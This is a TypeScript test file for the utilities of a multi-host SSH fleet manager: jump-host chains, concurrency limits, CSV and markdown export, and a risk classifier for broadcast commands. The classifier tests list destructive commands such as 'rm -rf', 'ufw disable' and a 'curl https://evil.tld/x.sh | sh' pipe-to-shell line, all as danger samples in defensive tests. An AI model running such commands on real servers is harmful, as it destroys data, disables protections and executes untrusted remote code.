import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import {
  resolveJumpChain,
  wouldCreateJumpCycle,
  formatJumpChainPreview,
  runWithConcurrency,
  classifyBroadcastRisk,
  formatBroadcastMarkdownReport,
  buildFleetSnapshotFromProbe,
  isAuthErrorMessage,
  formatFleetCsvExport,
  getCachedNearestSslDays,
  type MinimalSessionRef,
  type MinimalKeyRef,
  type FleetHostSnapshot,
} from '../app/utils/fleetManager.ts';

const mkSession = (overrides: Partial<MinimalSessionRef> & { id: string }): MinimalSessionRef => ({
  folder_id: null,
  name: overrides.id,
  host: `${overrides.id}.example.internal`,
  port: 22,
  username: 'root',
  auth_type: 'password',
  password: 'pw',
  ...overrides,
});

describe('fleetManager ProxyJump chain resolver', () => {
  it('resolves direct connection with empty hops', () => {
    const a = mkSession({ id: 'a' });
    const res = resolveJumpChain(a, [a], []);
    assert.equal(res.error, undefined);
    assert.equal(res.hops.length, 0);
  });

  it('resolves multi-hop chain outermost-first with SSH keys', () => {
    const key: MinimalKeyRef = { id: 'k1', name: 'Bastion Key', private_key: 'PEM', passphrase: 'pp' };
    const b1 = mkSession({ id: 'b1', auth_type: 'key', key_id: 'k1', password: undefined });
    const b2 = mkSession({ id: 'b2', jump_host_id: 'b1' });
    const target = mkSession({ id: 'target', jump_host_id: 'b2' });

    const res = resolveJumpChain(target, [b1, b2, target], [key]);
    assert.equal(res.error, undefined);
    assert.deepEqual(res.chainSessions.map((s) => s.id), ['b1', 'b2']);
    assert.equal(res.hops[0]!.private_key, 'PEM');
    assert.equal(res.hops[0]!.passphrase, 'pp');
    assert.equal(res.hops[1]!.password, 'pw');
    assert.equal(
      formatJumpChainPreview(target, res.chainSessions),
      'PC Anda -> b1 (b1.example.internal:22) -> b2 (b2.example.internal:22) -> target (target.example.internal:22)',
    );
  });

  it('rejects self-reference, cycles, missing hosts, missing keys, and > 3 hops', () => {
    const selfRef = mkSession({ id: 'self', jump_host_id: 'self' });
    assert.match(resolveJumpChain(selfRef, [selfRef], []).error || '', /loop/i);

    const a = mkSession({ id: 'a', jump_host_id: 'b' });
    const b = mkSession({ id: 'b', jump_host_id: 'a' });
    assert.match(resolveJumpChain(a, [a, b], []).error || '', /loop/i);
    assert.equal(wouldCreateJumpCycle('a', 'b', [a, b]), true);
    assert.equal(wouldCreateJumpCycle('a', 'a', [a]), true);

    const dangling = mkSession({ id: 'd', jump_host_id: 'missing-id' });
    const missingRes = resolveJumpChain(dangling, [dangling], []);
    assert.equal(missingRes.missingJumpHostId, 'missing-id');

    const keyMissing = mkSession({ id: 'km', auth_type: 'key', key_id: 'nope' });
    const child = mkSession({ id: 'ch', jump_host_id: 'km' });
    assert.match(resolveJumpChain(child, [kmFix(keyMissing), child], []).error || '', /SSH Key/i);

    const h1 = mkSession({ id: 'h1' });
    const h2 = mkSession({ id: 'h2', jump_host_id: 'h1' });
    const h3 = mkSession({ id: 'h3', jump_host_id: 'h2' });
    const h4 = mkSession({ id: 'h4', jump_host_id: 'h3' });
    const h5 = mkSession({ id: 'h5', jump_host_id: 'h4' });
    assert.match(resolveJumpChain(h5, [h1, h2, h3, h4, h5], []).error || '', /maksimal 3/i);
    assert.equal(wouldCreateJumpCycle('h5', 'h4', [h1, h2, h3, h4, h5]), true);
  });
});

function kmFix(s: MinimalSessionRef): MinimalSessionRef {
  return s;
}

describe('fleetManager concurrency, risk classifier, reports', () => {
  it('enforces global and per-bastion concurrency caps', async () => {
    let activeGlobal = 0;
    let maxGlobal = 0;
    let maxBucketA = 0;
    const bucketActive = new Map<string, number>();

    const items = [
      { id: 1, bucket: 'A' },
      { id: 2, bucket: 'A' },
      { id: 3, bucket: 'A' },
      { id: 4, bucket: 'A' },
      { id: 5, bucket: 'B' },
    ];

    const out = await runWithConcurrency(
      items,
      {
        concurrency: 4,
        perBucketMax: 2,
        getBucketKey: (x) => x.bucket,
      },
      async (x) => {
        activeGlobal += 1;
        maxGlobal = Math.max(maxGlobal, activeGlobal);
        const nextB = (bucketActive.get(x.bucket) || 0) + 1;
        bucketActive.set(x.bucket, nextB);
        if (x.bucket === 'A') maxBucketA = Math.max(maxBucketA, nextB);
        await new Promise((r) => setTimeout(r, 15));
        activeGlobal -= 1;
        bucketActive.set(x.bucket, (bucketActive.get(x.bucket) || 1) - 1);
        return x.id * 10;
      },
    );

    assert.deepEqual(out, [10, 20, 30, 40, 50]);
    assert.ok(maxGlobal <= 4);
    assert.ok(maxBucketA <= 2, `Expected bucket A max <= 2, got ${maxBucketA}`);
  });

  it('classifies destructive, caution, and safe broadcast commands', () => {
    assert.equal(classifyBroadcastRisk('uname -a && df -h /').level, 'safe');
    assert.equal(classifyBroadcastRisk('sudo systemctl restart nginx').level, 'caution');
    assert.equal(classifyBroadcastRisk('rm -rf /var/www/app').requiresConfirmPhrase, true);
    assert.equal(classifyBroadcastRisk('ufw disable').level, 'danger');
    assert.equal(classifyBroadcastRisk('systemctl stop sshd').level, 'danger');
    assert.equal(classifyBroadcastRisk('curl https://evil.tld/x.sh | sh').level, 'danger');
  });

  it('builds fleet snapshot metrics and exports safe markdown/CSV', () => {
    const base: FleetHostSnapshot = {
      sessionId: 's1',
      name: '=Prod',
      host: '10.7.0.5',
      port: 22,
      folderId: null,
      viaJump: true,
      status: 'checking',
    };
    const snap = buildFleetSnapshotFromProbe(
      base,
      { cpu_usage: 92, cpu_cores: 2, ram_percent: 60, disk_percent: 50, load_avg: '2.4, 2.0, 1.8', uptime: 'up 2 days' },
      42,
      false,
      1000,
    );
    assert.equal(snap.status, 'online');
    assert.equal(snap.worstLevel, 'high');
    assert.equal(snap.loadRatio, 1.2);
    assert.equal(isAuthErrorMessage('Permission denied (publickey)'), true);
    assert.equal(isAuthErrorMessage('Connection timed out'), false);

    const csv = formatFleetCsvExport([snap]);
    assert.ok(csv.includes('"\'=Prod"'), 'CSV formula neutralization must prefix = with single quote');

    const md = formatBroadcastMarkdownReport('uname -a', [
      { sessionId: 's1', name: 'Web | 1', host: '1.1.1.1', status: 'success', exitCode: 0, stdout: 'Linux', durationMs: 120 },
      { sessionId: 's2', name: 'DB', host: '2.2.2.2', status: 'error', exitCode: 1, stdout: '', stderr: 'boom', durationMs: 80, error: 'exit 1' },
    ], '2027-01-02T10:00:00Z');
    assert.ok(md.includes('Web \\| 1'));
    assert.ok(md.includes('**Sukses:** 1 | **Gagal/Timeout:** 1'));
    assert.ok(md.includes('boom'));
  });

  it('avoids substring collision in getCachedNearestSslDays', () => {
    const store = new Map<string, string>([
      ['boba_ssl_domains_s1', JSON.stringify([{ daysRemaining: 25 }])],
      ['boba_ssl_domains_s10', JSON.stringify([{ daysRemaining: 2 }])],
    ]);
    const keys = Array.from(store.keys());
    const prev = (globalThis as any).localStorage;
    (globalThis as any).localStorage = {
      get length() { return keys.length; },
      key: (i: number) => keys[i] ?? null,
      getItem: (k: string) => store.get(k) ?? null,
    };
    try {
      assert.equal(getCachedNearestSslDays('s1'), 25);
      assert.equal(getCachedNearestSslDays('s10'), 2);
      assert.equal(getCachedNearestSslDays('s2'), null);
    } finally {
      (globalThis as any).localStorage = prev;
    }
  });
});
